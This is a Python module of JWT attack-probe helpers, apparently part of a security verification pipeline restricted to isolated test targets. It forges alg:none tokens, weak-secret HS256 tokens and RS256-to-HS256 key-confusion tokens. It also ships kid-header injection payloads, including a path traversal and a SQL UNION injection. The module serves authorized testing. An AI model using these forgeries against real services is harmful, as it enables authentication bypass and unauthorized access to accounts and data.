"""Offline JWT forging helpers strictly for isolated managed verification targets.

Zero external crypto dependencies beyond the Python standard library.
Never use these helpers against unauthorized or non-isolated targets; callers
in the live verification pipeline must gate usage on ``ManagedStackHttpTransport``.
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
from collections.abc import Mapping, Sequence
from typing import Any

_ALLOWED_NONE_ALGS: frozenset[str] = frozenset({"none", "None", "NONE"})
DEFAULT_WEAK_JWT_SECRETS: tuple[str, ...] = (
    "secret",
    "changeme",
    "password",
    "jwt_secret",
    "123456",
)
DEFAULT_KID_PROBE_PAYLOADS: tuple[tuple[str, str, bytes], ...] = (
    ("kid_path_traversal_dev_null", "../../dev/null", b""),
    ("kid_sqli_union_secret", "' UNION SELECT 'secret'--", b"secret"),
)
_MAX_PROBE_VARIANTS = 32


def require_managed_target_context(is_managed: bool) -> None:
    """Guard ensuring forged test JWTs are only built for isolated managed targets."""
    if not is_managed:
        raise PermissionError(
            "JWT forging is restricted strictly to isolated managed verification targets"
        )


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def _b64url_decode(segment: str) -> bytes:
    if not isinstance(segment, str) or not segment:
        raise ValueError("JWT segment must be a non-empty string")
    padding = "=" * (-len(segment) % 4)
    try:
        return base64.urlsafe_b64decode((segment + padding).encode("ascii"))
    except Exception as exc:
        raise ValueError(f"Invalid base64url JWT segment: {exc}") from exc


def _encode_json_segment(payload: Mapping[str, Any]) -> str:
    if not isinstance(payload, Mapping):
        raise ValueError("JWT header/claims must be a mapping")
    raw = json.dumps(dict(payload), separators=(",", ":"), sort_keys=True).encode("utf-8")
    return _b64url_encode(raw)


def _to_secret_bytes(secret: str | bytes) -> bytes:
    if isinstance(secret, bytes):
        return secret
    if isinstance(secret, str):
        return secret.encode("utf-8")
    raise TypeError("JWT signing secret/key must be str or bytes")


def forge_alg_none_jwt(
    claims: Mapping[str, Any],
    header_extra: Mapping[str, Any] | None = None,
    *,
    alg: str = "none",
) -> str:
    """Build an unsigned ``alg: none`` test JWT with an empty signature segment."""
    if alg not in _ALLOWED_NONE_ALGS:
        raise ValueError(f"alg must be one of {sorted(_ALLOWED_NONE_ALGS)}, got {alg!r}")
    header: dict[str, Any] = {"typ": "JWT"}
    if header_extra:
        header.update(dict(header_extra))
    header["alg"] = alg
    return f"{_encode_json_segment(header)}.{_encode_json_segment(claims)}."


def forge_hs256_jwt(
    claims: Mapping[str, Any],
    secret: str | bytes,
    header_extra: Mapping[str, Any] | None = None,
) -> str:
    """Build an HS256-signed test JWT.

    Covers weak-secret probing, RS256->HS256 public-key confusion (pass PEM
    ``str`` or ``bytes`` as ``secret``), and ``kid`` header injection via
    ``header_extra`` (e.g. ``{"kid": "../../dev/null"}`` or SQLi payloads).
    """
    key_bytes = _to_secret_bytes(secret)
    header: dict[str, Any] = {"typ": "JWT"}
    if header_extra:
        header.update(dict(header_extra))
    header["alg"] = "HS256"
    signing_input = f"{_encode_json_segment(header)}.{_encode_json_segment(claims)}".encode(
        "ascii"
    )
    signature = hmac.new(key_bytes, signing_input, hashlib.sha256).digest()
    return f"{signing_input.decode('ascii')}.{_b64url_encode(signature)}"


def decode_jwt_unverified(token: str) -> dict[str, Any]:
    """Decode a JWT without verifying its signature.

    Returns ``{"header": dict, "payload": dict, "signature": str}``.
    """
    raw = str(token or "").strip()
    parts = raw.split(".")
    if len(parts) != 3:
        raise ValueError("Invalid JWT format: expected 3 dot-separated segments")
    header_raw, payload_raw, sig_part = parts
    header = json.loads(_b64url_decode(header_raw).decode("utf-8"))
    payload = json.loads(_b64url_decode(payload_raw).decode("utf-8"))
    if not isinstance(header, dict) or not isinstance(payload, dict):
        raise ValueError("JWT header and payload must decode to JSON objects")
    return {"header": header, "payload": payload, "signature": sig_part}


def build_jwt_probe_variants(
    sample_token: str,
    public_key_pem: str | bytes | None = None,
    weak_secrets: Sequence[str | bytes] = (),
    *,
    claim_overrides: Mapping[str, Any] | None = None,
    kid_payloads: Sequence[tuple[str, str, str | bytes]] | None = None,
    max_variants: int = 24,
) -> list[dict[str, Any]]:
    """Build bounded labeled JWT attack-probe variants from a sample test token."""
    cap = max(1, min(int(max_variants), _MAX_PROBE_VARIANTS))
    decoded = decode_jwt_unverified(sample_token)
    base_claims = dict(decoded["payload"])
    if claim_overrides:
        base_claims.update(dict(claim_overrides))

    variants: list[dict[str, Any]] = []

    def _push(
        label: str,
        attack_class: str,
        token: str,
        header: dict[str, Any],
    ) -> None:
        if len(variants) >= cap:
            return
        variants.append(
            {
                "label": label,
                "attack_class": attack_class,
                "token": token,
                "header": header,
                "claims": dict(base_claims),
            }
        )

    for alg_variant in ("none", "None", "NONE"):
        tok = forge_alg_none_jwt(base_claims, alg=alg_variant)
        _push(
            f"alg_{alg_variant}",
            "alg_none",
            tok,
            {"typ": "JWT", "alg": alg_variant},
        )

    if public_key_pem is not None:
        pem_bytes = _to_secret_bytes(public_key_pem)
        if pem_bytes.strip():
            tok = forge_hs256_jwt(base_claims, pem_bytes)
            _push(
                "rs256_to_hs256_pem",
                "alg_confusion",
                tok,
                {"typ": "JWT", "alg": "HS256"},
            )

    seen_secrets: set[bytes] = set()
    for secret in weak_secrets:
        sec_bytes = _to_secret_bytes(secret)
        if not sec_bytes or sec_bytes in seen_secrets:
            continue
        seen_secrets.add(sec_bytes)
        tok = forge_hs256_jwt(base_claims, sec_bytes)
        _push(
            f"weak_secret_{len(seen_secrets)}",
            "weak_secret",
            tok,
            {"typ": "JWT", "alg": "HS256"},
        )
        if len(variants) >= cap:
            break

    active_kid_payloads = (
        DEFAULT_KID_PROBE_PAYLOADS if kid_payloads is None else kid_payloads
    )
    for label, kid_value, kid_secret in active_kid_payloads:
        header_extra = {"kid": str(kid_value)}
        tok = forge_hs256_jwt(base_claims, kid_secret, header_extra=header_extra)
        _push(
            str(label),
            "kid_injection",
            tok,
            {"typ": "JWT", "alg": "HS256", **header_extra},
        )
        if len(variants) >= cap:
            break

    return variants


__all__ = [
    "DEFAULT_KID_PROBE_PAYLOADS",
    "DEFAULT_WEAK_JWT_SECRETS",
    "build_jwt_probe_variants",
    "decode_jwt_unverified",
    "forge_alg_none_jwt",
    "forge_hs256_jwt",
    "require_managed_target_context",
]
